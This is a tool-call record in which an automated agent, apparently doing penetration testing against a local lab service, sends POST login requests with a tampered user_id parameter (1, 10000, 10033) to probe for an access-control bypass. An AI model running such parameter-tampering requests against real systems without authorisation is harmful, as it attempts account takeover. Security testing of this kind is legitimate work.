# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"post_userid_1","params":{"form":{"password":"test","user_id":"1","username":"test"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:33047/password/test"},"reason":"POST 方式篡改 user_id=1 登录","tool_name":"do_http_request"},{"identifier":"post_userid_10000","params":{"form":{"password":"test","user_id":"10000","username":"test"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:33047/password/test"},"reason":"POST 方式篡改 user_id=10000 对照","tool_name":"do_http_request"},{"identifier":"post_userid_10033","params":{"form":{"password":"test","user_id":"10033","username":"test"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:33047/password/test"},"reason":"POST 方式篡改 user_id=10033 对照","tool_name":"do_http_request"}]}
```

